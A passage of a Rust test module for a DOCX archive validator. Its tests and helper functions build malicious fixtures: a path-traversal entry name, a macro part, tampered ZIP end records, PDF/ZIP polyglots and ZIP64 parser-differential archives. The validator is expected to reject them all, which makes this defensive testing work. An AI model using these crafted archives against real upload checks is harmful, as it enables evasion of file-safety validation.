        assert_eq!(document.tables[0].rows[0][0].paragraph_indices, vec![1]);
        assert_eq!((images.len(), images[0].text_char_offset), (1, 5));
        assert_eq!(images[0].bytes, png_bytes);
        assert_eq!((formulas.len(), formulas[0].text_char_offset), (1, 5));
        assert_eq!(formulas[0].latex, "x");
        // Later extractors must not leave the shared archive at an unusable position.
        assert_eq!(
            images,
            crate::docx::read_images_from_package(&mut package).unwrap()
        );
    }

    #[test]
    #[ignore = "manual parsing benchmark; no wall-clock assertion"]
    fn benchmark_shared_document_parsing() {
        for count in [100, 1_000, 5_000] {
            let paragraphs = (0..count)
                .map(|index| {
                    format!(
                        "<w:p><w:r><w:t>Question {index}: unique content {}</w:t></w:r></w:p>",
                        index * 37
                    )
                })
                .collect::<String>();
            let xml = format!(
                r#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>{paragraphs}</w:body></w:document>"#
            );
            let bytes = minimal_docx(&xml);
            let limits = DocxLimits::default();
            let mut repeated_times = Vec::new();
            let mut shared_times = Vec::new();
            for _ in 0..3 {
                let start = std::time::Instant::now();
                for _ in 0..3 {
                    let document = ValidatedPackage::open(&bytes, &limits)
                        .unwrap()
                        .read_document()
                        .unwrap();
                    assert_eq!(document.paragraphs.len(), count);
                    std::hint::black_box(document);
                }
                repeated_times.push(start.elapsed().as_micros());
                let start = std::time::Instant::now();
                let document = ValidatedPackage::open(&bytes, &limits)
                    .unwrap()
                    .read_document()
                    .unwrap();
                for _ in 0..3 {
                    std::hint::black_box(&document);
                }
                shared_times.push(start.elapsed().as_micros());
            }
            repeated_times.sort_unstable();
            shared_times.sort_unstable();
            println!(
                "DOCX_PARSE_BENCH paragraphs={count} archive_bytes={} repeated_us={} shared_us={}",
                bytes.len(),
                repeated_times[1],
                shared_times[1]
            );
        }
    }

    const DOCUMENT: &str = r#"<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:t>Hello</w:t></w:r></w:p></w:body>
</w:document>"#;

    #[test]
    fn accepts_a_minimal_bounded_docx() {
        let bytes = minimal_docx(DOCUMENT);
        let result = inspect_docx(Cursor::new(bytes), &DocxLimits::default()).unwrap();
        assert!(result.is_acceptable(), "{:?}", result.diagnostics);
        assert_eq!(result.package_kind, PackageKind::Document);
        assert_eq!(result.parts.len(), 4);
    }

    #[test]
    fn rejects_traversal_names_before_decompression() {
        let bytes = package_with_entries(&[
            ("[Content_Types].xml", CONTENT_TYPES.as_bytes()),
            ("_rels/.rels", ROOT_RELS.as_bytes()),
            ("word/document.xml", DOCUMENT.as_bytes()),
            ("../../outside.bin", b"bad"),
        ]);
        let result = inspect_docx(Cursor::new(bytes), &DocxLimits::default()).unwrap();
        assert!(!result.is_acceptable());
        assert!(
            result
                .diagnostics
                .iter()
                .any(|item| item.code == "DOCX_UNSAFE_PART_NAME")
        );
    }

    #[test]
    fn reports_declared_size_limits() {
        let bytes = minimal_docx(DOCUMENT);
        let limits = DocxLimits {
            max_xml_part_bytes: 8,
            ..DocxLimits::default()
        };
        let result = inspect_docx(Cursor::new(bytes), &limits).unwrap();
        assert!(
            result
                .diagnostics
                .iter()
                .any(|item| item.code == "DOCX_PART_TOO_LARGE")
        );
    }

    #[test]
    fn rejects_duplicate_and_active_content_parts() {
        let mut bytes = package_with_entries(&[
            ("[Content_Types].xml", CONTENT_TYPES.as_bytes()),
            ("_rels/.rels", ROOT_RELS.as_bytes()),
            ("word/document.xml", DOCUMENT.as_bytes()),
            ("word/styles-1.xml", b"<styles/>"),
            ("word/styles-2.xml", b"<duplicate/>"),
            ("word/vbaProject.bin", b"macro"),
        ]);
        rename_zip_entry(&mut bytes, "word/styles-2.xml", "word/styles-1.xml");

        let result = inspect_docx(Cursor::new(bytes), &DocxLimits::default()).unwrap();
        assert!(
            result
                .diagnostics
                .iter()
                .any(|item| item.code == "DOCX_DUPLICATE_PART")
        );
        assert!(
            result
                .diagnostics
                .iter()
                .any(|item| item.code == "DOCX_ACTIVE_CONTENT_PART")
        );
    }

    #[test]
    fn question_import_ignores_only_header_footer_external_images() {
        const EXTERNAL_IMAGE: &[u8] = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="file:///D:/missing/header.png" TargetMode="External"/>
</Relationships>"#;
        let limits = DocxLimits {
            allow_ignored_header_footer_external_images: true,
            ..DocxLimits::default()
        };
        let mut diagnostics = Vec::new();
        scan_relationships(
            EXTERNAL_IMAGE,
            "word/_rels/header1.xml.rels",
            &limits,
            &mut diagnostics,
        )
        .unwrap();
        assert!(diagnostics.iter().any(|item| {
            item.code == "DOCX_HEADER_FOOTER_EXTERNAL_IMAGE_IGNORED"
                && item.severity == DiagnosticSeverity::Warning
        }));
        assert!(
            !diagnostics
                .iter()
                .any(|item| item.severity == DiagnosticSeverity::Error)
        );

        diagnostics.clear();
        scan_relationships(
            EXTERNAL_IMAGE,
            "word/_rels/document.xml.rels",
            &limits,
            &mut diagnostics,
        )
        .unwrap();
        assert!(diagnostics.iter().any(|item| {
            item.code == "DOCX_EXTERNAL_RELATIONSHIP" && item.severity == DiagnosticSeverity::Error
        }));
    }

    #[test]
    fn mathtype_policy_only_allows_word_embeddings_prefix() {
        let allow_mathtype = DocxLimits {
            allow_mathtype_ole: true,
            ..DocxLimits::default()
        };
        assert!(active_part_reason("word/embeddings/oleObject1.bin", &allow_mathtype).is_none());
        assert!(active_part_reason("custom/embeddings/payload.bin", &allow_mathtype).is_some());
        assert!(active_part_reason("xl/embeddings/oleObject1.bin", &allow_mathtype).is_some());
        assert!(
            active_part_reason("word/embeddings/oleObject1.bin", &DocxLimits::default()).is_some()
        );
    }

    fn find_last_eocd_offset(bytes: &[u8]) -> usize {
        (0..=bytes.len() - ZIP_END_OF_CENTRAL_DIRECTORY_BYTES)
            .rev()
            .find(|&offset| {
                bytes[offset..offset + 4] == ZIP_END_OF_CENTRAL_DIRECTORY_SIGNATURE
                    && offset
                        + ZIP_END_OF_CENTRAL_DIRECTORY_BYTES
                        + usize::from(read_le_u16(bytes, offset + 20))
                        == bytes.len()
            })
            .expect("fixture ZIP must contain a standard EOCD")
    }

    fn convert_zip32_to_zip64_with_sentinel_entries(mut zip32: Vec<u8>) -> Vec<u8> {
        let eocd_pos = find_last_eocd_offset(&zip32);
        let eocd = zip32[eocd_pos..].to_vec();
        let entries_on_disk = u64::from(read_le_u16(&eocd, 8));
        let total_entries = u64::from(read_le_u16(&eocd, 10));
        let cd_size = u64::from(read_le_u32(&eocd, 12));
        let cd_offset = u64::from(read_le_u32(&eocd, 16));

        zip32.truncate(eocd_pos);
        let zip64_eocd_offset = zip32.len() as u64;

        // 写入 56 字节 ZIP64 EOCD Record
        zip32.extend_from_slice(&ZIP64_EOCD_RECORD_SIGNATURE);
        zip32.extend_from_slice(&44u64.to_le_bytes()); // record size (excluding first 12 bytes)
        zip32.extend_from_slice(&45u16.to_le_bytes()); // version made by
        zip32.extend_from_slice(&45u16.to_le_bytes()); // version needed
        zip32.extend_from_slice(&0u32.to_le_bytes()); // disk number
        zip32.extend_from_slice(&0u32.to_le_bytes()); // cd start disk
        zip32.extend_from_slice(&entries_on_disk.to_le_bytes());
        zip32.extend_from_slice(&total_entries.to_le_bytes());
        zip32.extend_from_slice(&cd_size.to_le_bytes());
        zip32.extend_from_slice(&cd_offset.to_le_bytes());

        // 写入 20 字节 ZIP64 EOCD Locator
        zip32.extend_from_slice(&ZIP64_EOCD_LOCATOR_SIGNATURE);
        zip32.extend_from_slice(&0u32.to_le_bytes()); // zip64 eocd disk
        zip32.extend_from_slice(&zip64_eocd_offset.to_le_bytes());
        zip32.extend_from_slice(&1u32.to_le_bytes()); // total disks

        // 写入标准 EOCD，并将 entries_on_disk 与 total_entries 置为 ZIP64 哨兵 0xFFFF
        let mut new_eocd = eocd;
        new_eocd[8..10].copy_from_slice(&u16::MAX.to_le_bytes());
        new_eocd[10..12].copy_from_slice(&u16::MAX.to_le_bytes());
        zip32.extend_from_slice(&new_eocd);
        zip32
    }

    #[test]
    fn accepts_valid_zip64_docx_with_eocd_sentinel() {
        let zip64 = convert_zip32_to_zip64_with_sentinel_entries(minimal_docx(DOCUMENT));
        let inspection = inspect_docx(Cursor::new(&zip64), &DocxLimits::default()).unwrap();
        assert!(inspection.is_acceptable(), "{:?}", inspection.diagnostics);
        assert_eq!(inspection.package_kind, PackageKind::Document);
        assert_eq!(inspection.parts.len(), 4);
        assert!(ValidatedPackage::open(&zip64, &DocxLimits::default()).is_ok());
    }

    #[test]
    fn rejects_eocd_total_entries_tampering_trailing_bytes_and_fake_comment_eocd() {
        // 1. 篡改 EOCD +10..+12（仅改 total_entries 企图绕过重名或条目数校验）必须被拒绝
        let mut tampered_total = package_with_entries(&[
            ("[Content_Types].xml", CONTENT_TYPES.as_bytes()),
            ("_rels/.rels", ROOT_RELS.as_bytes()),
            ("word/document.xml", DOCUMENT.as_bytes()),
            ("word/styles-1.xml", b"<styles/>"),
            ("word/styles-2.xml", b"<duplicate/>"),
        ]);
        rename_zip_entry(
            &mut tampered_total,
            "word/styles-2.xml",
            "word/styles-1.xml",
        );
        let eocd_pos = find_last_eocd_offset(&tampered_total);
        tampered_total[eocd_pos + 10..eocd_pos + 12].copy_from_slice(&4u16.to_le_bytes());
        assert!(
            inspect_docx(Cursor::new(&tampered_total), &DocxLimits::default()).is_err(),
            "篡改 EOCD +10..+12 必须直接拒绝"
        );

        // 即使同时篡改 entries_on_disk 与 total_entries，也因 cd_size 扫描边界不符被拒绝
        tampered_total[eocd_pos + 8..eocd_pos + 10].copy_from_slice(&4u16.to_le_bytes());
        assert!(
            inspect_docx(Cursor::new(&tampered_total), &DocxLimits::default()).is_err(),
            "同时篡改 entries_on_disk 与 total_entries 必须因中央目录边界不符被拒绝"
        );

        // 2. 文件尾追加 1 字节垃圾数据必须被拒绝
        let mut with_trailing = minimal_docx(DOCUMENT);
        with_trailing.push(0x00);
        assert!(
            inspect_docx(Cursor::new(&with_trailing), &DocxLimits::default()).is_err(),
            "文件尾追加未声明字节必须被拒绝"
        );

        // 3. 在真 EOCD 注释尾部塞入 22 字节伪造 EOCD（空归档假签名）必须被拒绝
        let mut with_fake_comment_eocd = minimal_docx(DOCUMENT);
        let eocd_pos = find_last_eocd_offset(&with_fake_comment_eocd);
        with_fake_comment_eocd[eocd_pos + 20..eocd_pos + 22]
            .copy_from_slice(&(ZIP_END_OF_CENTRAL_DIRECTORY_BYTES as u16).to_le_bytes());
        let mut fake_eocd = [0u8; ZIP_END_OF_CENTRAL_DIRECTORY_BYTES];
        fake_eocd[0..4].copy_from_slice(&ZIP_END_OF_CENTRAL_DIRECTORY_SIGNATURE);
        with_fake_comment_eocd.extend_from_slice(&fake_eocd);
        assert!(
            inspect_docx(Cursor::new(&with_fake_comment_eocd), &DocxLimits::default()).is_err(),
            "注释尾伪造 22 字节假 EOCD 必须被拒绝"
        );
    }

    #[test]
    fn reports_structured_docx_prepended_data_diagnostic_and_rejects_package() {
        let mut prepended = b"STUB-HEADER-BYTES".to_vec();
        prepended.extend_from_slice(&minimal_docx(DOCUMENT));

        let inspection = inspect_docx(Cursor::new(&prepended), &DocxLimits::default())
            .expect("带前导数据的 ZIP 应返回结构化诊断而不是通用 IO 错误");
        assert!(!inspection.is_acceptable());
        assert!(
            inspection
                .diagnostics
                .iter()
                .any(|item| item.code == "DOCX_PREPENDED_DATA"
                    && item.severity == DiagnosticSeverity::Error
                    && item.message.contains("17 byte(s)")),
            "{:?}",
            inspection.diagnostics
        );
        let err = ValidatedPackage::open(&prepended, &DocxLimits::default())
            .err()
            .expect("ValidatedPackage::open 必须严格拒绝带前导数据的归档");
        match err {
            DocxError::Rejected { diagnostics } => {
                assert!(diagnostics.iter().any(|d| d.code == "DOCX_PREPENDED_DATA"));
            }
            other => panic!("期望 Rejected(DOCX_PREPENDED_DATA)，实际：{other:?}"),
        }

        // ZIP64 归档带前导字节也必须报告 DOCX_PREPENDED_DATA 并严拒
        let mut zip64_prepended = b"PREFIX64".to_vec();
        zip64_prepended.extend_from_slice(&convert_zip32_to_zip64_with_sentinel_entries(
            minimal_docx(DOCUMENT),
        ));
        let zip64_inspection = inspect_docx(Cursor::new(&zip64_prepended), &DocxLimits::default())
            .expect("带前导数据的 ZIP64 应返回结构化诊断");
        assert!(!zip64_inspection.is_acceptable());
        assert!(
            zip64_inspection
                .diagnostics
                .iter()
                .any(|item| item.code == "DOCX_PREPENDED_DATA")
        );

        // 非前导数据篡改（缩小 cd_offset 使 cd_end < eocd_pos，但平移偏移处无 PK\x01\x02）不得误判为前导数据
        let mut corrupted_cd_offset = minimal_docx(DOCUMENT);
        let eocd_pos = find_last_eocd_offset(&corrupted_cd_offset);
        let bad_offset = read_le_u32(&corrupted_cd_offset, eocd_pos + 16).saturating_sub(1);
        corrupted_cd_offset[eocd_pos + 16..eocd_pos + 20]
            .copy_from_slice(&bad_offset.to_le_bytes());
        assert!(
            inspect_docx(Cursor::new(&corrupted_cd_offset), &DocxLimits::default()).is_err(),
            "非法篡改 cd_offset（非真实前导偏移）必须直接作为损坏 ZIP 拒收"
        );

        // 仅写入 ZIP64 哨兵但缺少 ZIP64 Locator 必须被拒收
        let mut orphan_sentinel = minimal_docx(DOCUMENT);
        let eocd_pos = find_last_eocd_offset(&orphan_sentinel);
        orphan_sentinel[eocd_pos + 10..eocd_pos + 12].copy_from_slice(&u16::MAX.to_le_bytes());
        assert!(
            inspect_docx(Cursor::new(&orphan_sentinel), &DocxLimits::default()).is_err(),
            "缺少 ZIP64 Locator 的孤立哨兵必须被拒收"
        );
    }

    fn build_zip32_adjusted_polyglot(zip32: &[u8], prefix: &[u8]) -> Vec<u8> {
        let shift = u32::try_from(prefix.len()).expect("prefix fits in u32");
        let orig_eocd_pos = find_last_eocd_offset(zip32);
        let entry_count = usize::from(read_le_u16(zip32, orig_eocd_pos + 10));
        let orig_cd_offset = usize::try_from(read_le_u32(zip32, orig_eocd_pos + 16)).unwrap();

        let mut polyglot = Vec::with_capacity(prefix.len() + zip32.len());
        polyglot.extend_from_slice(prefix);
        polyglot.extend_from_slice(zip32);

        let new_cd_offset = orig_cd_offset + prefix.len();
        let new_eocd_pos = orig_eocd_pos + prefix.len();
        polyglot[new_eocd_pos + 16..new_eocd_pos + 20]
            .copy_from_slice(&(u32::try_from(new_cd_offset).unwrap()).to_le_bytes());

        let mut cursor = new_cd_offset;
        for _ in 0..entry_count {
            assert_eq!(
                &polyglot[cursor..cursor + 4],
                &ZIP_CENTRAL_DIRECTORY_HEADER_SIGNATURE
            );
            let name_len = usize::from(read_le_u16(&polyglot, cursor + 28));
            let extra_len = usize::from(read_le_u16(&polyglot, cursor + 30));
            let comment_len = usize::from(read_le_u16(&polyglot, cursor + 32));
            let orig_local_offset = read_le_u32(&polyglot, cursor + 42);
            polyglot[cursor + 42..cursor + 46]
                .copy_from_slice(&(orig_local_offset + shift).to_le_bytes());
            cursor += ZIP_CENTRAL_DIRECTORY_HEADER_BYTES + name_len + extra_len + comment_len;
        }
        assert_eq!(cursor, new_eocd_pos);
        polyglot
    }

    fn build_zip64_adjusted_polyglot(zip32: &[u8], prefix: &[u8]) -> Vec<u8> {
        let shift = prefix.len() as u64;
        let orig_eocd_pos = find_last_eocd_offset(zip32);
        let entry_count = usize::from(read_le_u16(zip32, orig_eocd_pos + 10));
        let orig_cd_offset = usize::try_from(read_le_u32(zip32, orig_eocd_pos + 16)).unwrap();
        let orig_cd_size = usize::try_from(read_le_u32(zip32, orig_eocd_pos + 12)).unwrap();

        let mut polyglot = Vec::with_capacity(prefix.len() + zip32.len() + 512);
        polyglot.extend_from_slice(prefix);
        polyglot.extend_from_slice(&zip32[..orig_cd_offset]);

        let new_cd_offset = polyglot.len() as u64;
        let mut src_cursor = orig_cd_offset;
        for _ in 0..entry_count {
            assert_eq!(
                &zip32[src_cursor..src_cursor + 4],
                &ZIP_CENTRAL_DIRECTORY_HEADER_SIGNATURE
            );
            let mut header = [0u8; ZIP_CENTRAL_DIRECTORY_HEADER_BYTES];
            header.copy_from_slice(
                &zip32[src_cursor..src_cursor + ZIP_CENTRAL_DIRECTORY_HEADER_BYTES],
            );
            let compressed_size = u64::from(read_le_u32(&header, 20));
            let uncompressed_size = u64::from(read_le_u32(&header, 24));
            let name_len = usize::from(read_le_u16(&header, 28));
            let extra_len = usize::from(read_le_u16(&header, 30));
            let comment_len = usize::from(read_le_u16(&header, 32));
            let local_offset = u64::from(read_le_u32(&header, 42)) + shift;

            let name_start = src_cursor + ZIP_CENTRAL_DIRECTORY_HEADER_BYTES;
            let extra_start = name_start + name_len;
            let comment_start = extra_start + extra_len;
            let next_src = comment_start + comment_len;

            // 前置一个非 ZIP64 extra 子块，再追加按 APPNOTE 4.5.3 顺序排列的 0x0001 ZIP64 Extra Field
            // （uncompressed_size + compressed_size + local_header_offset 共 24 字节）。
            let mut new_extra = zip32[extra_start..comment_start].to_vec();
            new_extra.extend_from_slice(&0x5555u16.to_le_bytes());
            new_extra.extend_from_slice(&2u16.to_le_bytes());
            new_extra.extend_from_slice(&[0xaa, 0xbb]);
            new_extra.extend_from_slice(&ZIP64_EXTRA_FIELD_HEADER_ID.to_le_bytes());
            new_extra.extend_from_slice(&24u16.to_le_bytes());
            new_extra.extend_from_slice(&uncompressed_size.to_le_bytes());
            new_extra.extend_from_slice(&compressed_size.to_le_bytes());
            new_extra.extend_from_slice(&local_offset.to_le_bytes());

            header[20..24].copy_from_slice(&u32::MAX.to_le_bytes());
            header[24..28].copy_from_slice(&u32::MAX.to_le_bytes());
            header[30..32].copy_from_slice(&u16::try_from(new_extra.len()).unwrap().to_le_bytes());
            header[42..46].copy_from_slice(&u32::MAX.to_le_bytes());

            polyglot.extend_from_slice(&header);
            polyglot.extend_from_slice(&zip32[name_start..extra_start]);
            polyglot.extend_from_slice(&new_extra);
            polyglot.extend_from_slice(&zip32[comment_start..next_src]);
            src_cursor = next_src;
        }
        assert_eq!(src_cursor, orig_cd_offset + orig_cd_size);

        let new_cd_size = polyglot.len() as u64 - new_cd_offset;
        let zip64_eocd_offset = polyglot.len() as u64;
        polyglot.extend_from_slice(&ZIP64_EOCD_RECORD_SIGNATURE);
        polyglot.extend_from_slice(&44u64.to_le_bytes());
        polyglot.extend_from_slice(&45u16.to_le_bytes());
        polyglot.extend_from_slice(&45u16.to_le_bytes());
        polyglot.extend_from_slice(&0u32.to_le_bytes());
        polyglot.extend_from_slice(&0u32.to_le_bytes());
        polyglot.extend_from_slice(&(entry_count as u64).to_le_bytes());
        polyglot.extend_from_slice(&(entry_count as u64).to_le_bytes());
        polyglot.extend_from_slice(&new_cd_size.to_le_bytes());
        polyglot.extend_from_slice(&new_cd_offset.to_le_bytes());

        polyglot.extend_from_slice(&ZIP64_EOCD_LOCATOR_SIGNATURE);
        polyglot.extend_from_slice(&0u32.to_le_bytes());
        polyglot.extend_from_slice(&zip64_eocd_offset.to_le_bytes());
        polyglot.extend_from_slice(&1u32.to_le_bytes());

        let mut eocd = zip32[orig_eocd_pos..].to_vec();
        eocd[8..10].copy_from_slice(&u16::MAX.to_le_bytes());
        eocd[10..12].copy_from_slice(&u16::MAX.to_le_bytes());
        eocd[12..16].copy_from_slice(&u32::MAX.to_le_bytes());
        eocd[16..20].copy_from_slice(&u32::MAX.to_le_bytes());
        polyglot.extend_from_slice(&eocd);
        polyglot
    }

    #[test]
    fn rejects_zip_adjusted_offset_polyglots_for_zip32_and_zip64() {
        let base = minimal_docx(DOCUMENT);
        let prefix = b"%PDF-1.7\nSTUB-POLYGLOT\n";

        // 1. ZIP32 偏移重算型 Polyglot（zip -A）：ZipArchive::offset() 为 0，必须被精准检出 DOCX_PREPENDED_DATA
        let zip32_polyglot = build_zip32_adjusted_polyglot(&base, prefix);
        assert_eq!(
            ZipArchive::new(Cursor::new(&zip32_polyglot))
                .unwrap()
                .offset(),
            0,
            "zip -A 偏移重算型归档会让 ZipArchive::offset() 报告 0"
        );
        let inspection = inspect_docx(Cursor::new(&zip32_polyglot), &DocxLimits::default())
            .expect("ZIP32 zip -A Polyglot 应返回结构化 DOCX_PREPENDED_DATA 诊断");
        assert!(!inspection.is_acceptable());
        assert!(
            inspection.diagnostics.iter().any(|item| {
                item.code == "DOCX_PREPENDED_DATA"
                    && item.severity == DiagnosticSeverity::Error
                    && item.message.contains(&format!("{} byte(s)", prefix.len()))
            }),
            "{:?}",
            inspection.diagnostics
        );
        match ValidatedPackage::open(&zip32_polyglot, &DocxLimits::default())
            .err()
            .expect("ValidatedPackage::open 必须拒绝 ZIP32 zip -A Polyglot")
        {
            DocxError::Rejected { diagnostics } => {
                assert!(diagnostics.iter().any(|d| d.code == "DOCX_PREPENDED_DATA"));
            }
            other => panic!("期望 Rejected(DOCX_PREPENDED_DATA)，实际：{other:?}"),
        }

        // 2. ZIP64 Extra Field 偏移重算型 Polyglot：按 APPNOTE 4.5.3 解析 0x0001 后精准报 DOCX_PREPENDED_DATA
        let zip64_polyglot = build_zip64_adjusted_polyglot(&base, prefix);
        let cd = inspect_zip_central_directory(
            &mut Cursor::new(&zip64_polyglot),
            zip64_polyglot.len() as u64,
            DocxLimits::default().max_entries,
        )
        .expect("ZIP64 zip -A 中央目录扫描应返回精确前导字节数");
        assert_eq!(cd.prepended_bytes, prefix.len() as u64);
        let zip64_inspection = inspect_docx(Cursor::new(&zip64_polyglot), &DocxLimits::default())
            .expect("ZIP64 zip -A Polyglot 应返回结构化 DOCX_PREPENDED_DATA 诊断");
        assert!(!zip64_inspection.is_acceptable());
        assert!(
            zip64_inspection.diagnostics.iter().any(|item| {
                item.code == "DOCX_PREPENDED_DATA"
                    && item.severity == DiagnosticSeverity::Error
                    && item.message.contains(&format!("{} byte(s)", prefix.len()))
            }),
            "{:?}",
            zip64_inspection.diagnostics
        );
        match ValidatedPackage::open(&zip64_polyglot, &DocxLimits::default())
            .err()
            .expect("ValidatedPackage::open 必须拒绝 ZIP64 zip -A Polyglot")
        {
            DocxError::Rejected { diagnostics } => {
                assert!(diagnostics.iter().any(|d| d.code == "DOCX_PREPENDED_DATA"));
            }
            other => panic!("期望 Rejected(DOCX_PREPENDED_DATA)，实际：{other:?}"),
        }

        // 3. 偏移 0 不以 PK\x03\x04 开头但声称 local_header_offset == 0 的畸形归档必须直接拒收
        let mut forged_zero_sig = base;
        forged_zero_sig[0..4].copy_from_slice(b"%PDF");
        assert!(
            inspect_zip_central_directory(
                &mut Cursor::new(&forged_zero_sig),
                forged_zero_sig.len() as u64,
                DocxLimits::default().max_entries,
            )
            .is_err(),
            "偏移 0 非 PK\\x03\\x04 的非前导归档必须直接报错拒收"
        );
    }

    fn rewrite_zip32_central_directory_entries<F>(
        zip32: &[u8],
        prefix: &[u8],
        mut mutate_entry: F,
    ) -> Vec<u8>
    where
        F: FnMut(usize, &mut [u8; ZIP_CENTRAL_DIRECTORY_HEADER_BYTES], u64, u64, u64, &mut Vec<u8>),
    {
        let shift = prefix.len() as u64;
        let orig_eocd_pos = find_last_eocd_offset(zip32);
        let entry_count = usize::from(read_le_u16(zip32, orig_eocd_pos + 10));
        let orig_cd_offset = usize::try_from(read_le_u32(zip32, orig_eocd_pos + 16)).unwrap();
        let orig_cd_size = usize::try_from(read_le_u32(zip32, orig_eocd_pos + 12)).unwrap();

        let mut out = Vec::with_capacity(prefix.len() + zip32.len() + 512);
        out.extend_from_slice(prefix);
        out.extend_from_slice(&zip32[..orig_cd_offset]);

        let new_cd_offset = out.len();
        let mut src_cursor = orig_cd_offset;
        for index in 0..entry_count {
            assert_eq!(
                &zip32[src_cursor..src_cursor + 4],
                &ZIP_CENTRAL_DIRECTORY_HEADER_SIGNATURE
            );
            let mut header = [0u8; ZIP_CENTRAL_DIRECTORY_HEADER_BYTES];
            header.copy_from_slice(
                &zip32[src_cursor..src_cursor + ZIP_CENTRAL_DIRECTORY_HEADER_BYTES],
            );
            let compressed_size = u64::from(read_le_u32(&header, 20));
            let uncompressed_size = u64::from(read_le_u32(&header, 24));
            let name_len = usize::from(read_le_u16(&header, 28));
            let extra_len = usize::from(read_le_u16(&header, 30));
            let comment_len = usize::from(read_le_u16(&header, 32));
            let shifted_local_offset = u64::from(read_le_u32(&header, 42)) + shift;

            let name_start = src_cursor + ZIP_CENTRAL_DIRECTORY_HEADER_BYTES;
            let extra_start = name_start + name_len;
            let comment_start = extra_start + extra_len;
            let next_src = comment_start + comment_len;

            let mut extra = zip32[extra_start..comment_start].to_vec();
            mutate_entry(
                index,
                &mut header,
                uncompressed_size,
                compressed_size,
                shifted_local_offset,
                &mut extra,
            );
            header[30..32].copy_from_slice(&u16::try_from(extra.len()).unwrap().to_le_bytes());

            out.extend_from_slice(&header);
            out.extend_from_slice(&zip32[name_start..extra_start]);
            out.extend_from_slice(&extra);
            out.extend_from_slice(&zip32[comment_start..next_src]);
            src_cursor = next_src;
        }
        assert_eq!(src_cursor, orig_cd_offset + orig_cd_size);

        let new_cd_size = out.len() - new_cd_offset;
        let mut eocd = zip32[orig_eocd_pos..].to_vec();
        eocd[12..16].copy_from_slice(&u32::try_from(new_cd_size).unwrap().to_le_bytes());
        eocd[16..20].copy_from_slice(&u32::try_from(new_cd_offset).unwrap().to_le_bytes());
        out.extend_from_slice(&eocd);
        out
    }

    #[test]
    fn zip64_extra_field_parser_matches_zip_crate_and_blocks_parser_differentials() {
        let base = minimal_docx(DOCUMENT);

        // 1. Parser Differential 绕过：local_header_offset_32 == 0 + 24 字节 0x0001 子块
        //    + 偏移 0 伪造 PK\x03\x04 前导载荷；zip-8.6.0 会用 block[16..24] 覆写 header_start，
        //    而 APPNOTE / zip-9.8.2 会保留 32 位 0，两套语义冲突必须直接在中央目录预检阶段拒收。
        let forged_prefix = b"PK\x03\x04FORGED-POLYGLOT-PRELUDE";
        let differential_polyglot = rewrite_zip32_central_directory_entries(
            &base,
            forged_prefix,
            |_index, header, uncomp, comp, shifted_offset, extra| {
                // 故意将 32 位 local_header_offset 置 0（非 u32::MAX），企图制造 zip-8 vs zip-9 分裂
                header[42..46].copy_from_slice(&0u32.to_le_bytes());
                extra.extend_from_slice(&ZIP64_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                extra.extend_from_slice(&24u16.to_le_bytes());
                extra.extend_from_slice(&uncomp.to_le_bytes());
                extra.extend_from_slice(&comp.to_le_bytes());
                extra.extend_from_slice(&shifted_offset.to_le_bytes());
            },
        );
        {
            let mut archive = ZipArchive::new(Cursor::new(&differential_polyglot)).unwrap();
            assert_eq!(archive.offset(), 0);
            assert_eq!(
                archive.by_index_raw(0).unwrap().header_start(),
                forged_prefix.len() as u64,
                "zip-8.6.0 确实会在 len >= 24 时无条件以 block[16..24] 覆写 header_start"
            );
            // 验证终极防线：即便上游中央目录预检未报告 prepended_bytes，仍会借 file.header_start() 补发 DOCX_PREPENDED_DATA
            let fake_cd = ZipCentralDirectoryInspection {
                declared_entry_count: archive.len() as u64,
                total_entries: archive.len(),
                exceeds_max_entries: false,
                prepended_bytes: 0,
                central_directory_offset: u64::from(read_le_u32(
                    &differential_polyglot,
                    find_last_eocd_offset(&differential_polyglot) + 16,
                )),
                duplicate_raw_names: Vec::new(),
                has_ambiguous_legacy_encoding: false,
            };
            let defense_inspection = inspect_archive_with_central_directory(
                &mut archive,
                Some(differential_polyglot.len() as u64),
                &fake_cd,
                &DocxLimits::default(),
            )
            .unwrap();
            assert!(!defense_inspection.is_acceptable());
            assert!(
                defense_inspection.diagnostics.iter().any(|item| item.code
                    == "DOCX_PREPENDED_DATA"
                    && item
                        .message
                        .contains(&format!("{} byte(s)", forged_prefix.len()))),
                "{:?}",
                defense_inspection.diagnostics
            );
        }
        let cd_err = inspect_zip_central_directory(
            &mut Cursor::new(&differential_polyglot),
            differential_polyglot.len() as u64,
            DocxLimits::default().max_entries,
        )
        .expect_err("24 字节 0x0001 与 32 位字段冲突必须直接在中央目录预检拒收");
        assert!(
            cd_err
                .to_string()
                .contains("diverges between zip-8 and APPNOTE/zip-9"),
            "{cd_err}"
        );
        assert!(inspect_docx(Cursor::new(&differential_polyglot), &DocxLimits::default()).is_err());
        assert!(ValidatedPackage::open(&differential_polyglot, &DocxLimits::default()).is_err());

        // 2. 重复 0x0001 子块必须被严格拒收，杜绝多块覆盖分歧
        let duplicate_zip64_extra = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, _header, uncomp, comp, offset, extra| {
                if index == 0 {
                    for _ in 0..2 {
                        extra.extend_from_slice(&ZIP64_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                        extra.extend_from_slice(&24u16.to_le_bytes());
                        extra.extend_from_slice(&uncomp.to_le_bytes());
                        extra.extend_from_slice(&comp.to_le_bytes());
                        extra.extend_from_slice(&offset.to_le_bytes());
                    }
                }
            },
        );
        let err = inspect_zip_central_directory(
            &mut Cursor::new(&duplicate_zip64_extra),
            duplicate_zip64_extra.len() as u64,
            DocxLimits::default().max_entries,
        )
        .expect_err("重复 0x0001 子块必须直接拒收");
        assert!(
            err.to_string().contains("duplicate ZIP64 extra field"),
            "{err}"
        );
        assert!(inspect_docx(Cursor::new(&duplicate_zip64_extra), &DocxLimits::default()).is_err());
        assert!(ValidatedPackage::open(&duplicate_zip64_extra, &DocxLimits::default()).is_err());

        // 3a. 仅 local_header_offset_32 == u32::MAX 但塞入 24B 块 [uncomp, comp, offset]：
        //     zip-8.6.0 读 block[16..24] 得到 offset，而 APPNOTE / zip-9.8.2 读 block[0..8] 得到 uncomp，
